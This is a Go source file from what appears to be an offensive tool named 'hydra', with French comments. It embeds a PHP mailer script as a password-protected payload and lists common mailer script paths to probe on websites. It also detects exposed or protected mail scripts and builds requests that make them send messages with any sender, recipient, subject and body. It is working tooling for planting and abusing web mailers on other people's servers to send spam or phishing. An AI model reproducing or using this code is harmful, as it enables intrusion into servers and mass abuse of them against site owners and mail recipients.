package mailer

import (
	"crypto/rand"
	"crypto/sha256"
	_ "embed"
	"encoding/hex"
	"net/url"
	"strings"

	"hydra/internal/addons"
)

//go:embed leafmailer.php
var charge []byte

// Candidats liste les noms de scripts d'envoi courants.
var Candidats = []string{
	"/leafmailer.php",
	"/mailer.php",
	"/mail.php",
	"/sendmail.php",
	"/smtp.php",
	"/mailtest.php",
	"/testmail.php",
	"/mailer/index.php",
	"/mail/index.php",
	"/send/index.php",
	"/leafmailer/index.php",
}

// MotDePasse produit un secret d'accès de seize caractères.
func MotDePasse() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	brut := make([]byte, 16)
	if _, err := rand.Read(brut); err != nil {
		return "hydra0000hydra000"
	}
	for i := range brut {
		brut[i] = alphabet[int(brut[i])%len(alphabet)]
	}
	return string(brut)
}

// Charge renvoie la charge utile protégée par l'empreinte du mot de passe.
func Charge(motDePasse string) []byte {
	somme := sha256.Sum256([]byte(motDePasse))
	return []byte(strings.ReplaceAll(string(charge), "__HASH__", hex.EncodeToString(somme[:])))
}

// Signature reconnaît un script d'envoi, sans lui faire envoyer de message.
func Signature(body []byte) bool {
	texte := strings.ToLower(strings.TrimSpace(string(body)))
	if texte == "" || len(texte) > 64*1024 {
		return false
	}
	if strings.Contains(texte, `name="to"`) && strings.Contains(texte, `name="subject"`) {
		return true
	}
	if len(texte) < 200 && (strings.HasPrefix(texte, "sent") || strings.HasPrefix(texte, "error") || strings.HasPrefix(texte, "missing")) {
		return true
	}
	return false
}

// Protege indique que le script demande un mot de passe avant d'envoyer.
func Protege(body []byte) bool {
	texte := strings.ToLower(string(body))
	return strings.Contains(texte, `name="pass"`) || strings.Contains(texte, `type="password"`) || strings.Contains(texte, "password")
}

// Lien compose l'appel d'envoi, avec le mot de passe éventuel.
func Lien(base *url.URL, chemin, destinataire, expediteur, sujet, corps, motDePasse string) string {
	copie := *base
	copie.Path = chemin
	valeurs := url.Values{
		"to":      {destinataire},
		"from":    {expediteur},
		"subject": {sujet},
		"body":    {corps},
	}
	if motDePasse != "" {
		valeurs.Set("pass", motDePasse)
	}
	copie.RawQuery = valeurs.Encode()
	return copie.String()
}

// Verdict classe la réponse d'un script d'envoi.
func Verdict(body []byte) (addons.Status, string) {
	texte := strings.ToLower(strings.TrimSpace(string(body)))
	switch {
	case strings.Contains(texte, "sent"), strings.Contains(texte, "message envoyé"):
		return addons.StatusValid, "message accepté par le script"
	case strings.Contains(texte, "error"), strings.Contains(texte, "could not"), strings.Contains(texte, "failed"):
		motif := strings.TrimSpace(string(body))
		if len(motif) > 160 {
			motif = motif[:160]
		}
		return addons.StatusRejected, "script en erreur: " + motif
	}
	return addons.StatusReview, "réponse du script non concluante"
}
